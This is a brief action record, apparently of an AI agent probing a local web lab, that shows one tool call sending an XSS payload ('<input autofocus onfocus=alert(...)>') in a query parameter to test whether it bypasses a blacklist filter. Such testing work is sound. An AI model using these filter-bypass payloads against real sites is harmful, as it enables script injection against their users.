# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if \u003cinput\u003e tag with autofocus/onfocus bypasses blacklist filter","directly_call_identifier":"bypass_input_autofocus_onfocus","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cinput autofocus onfocus=alert('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

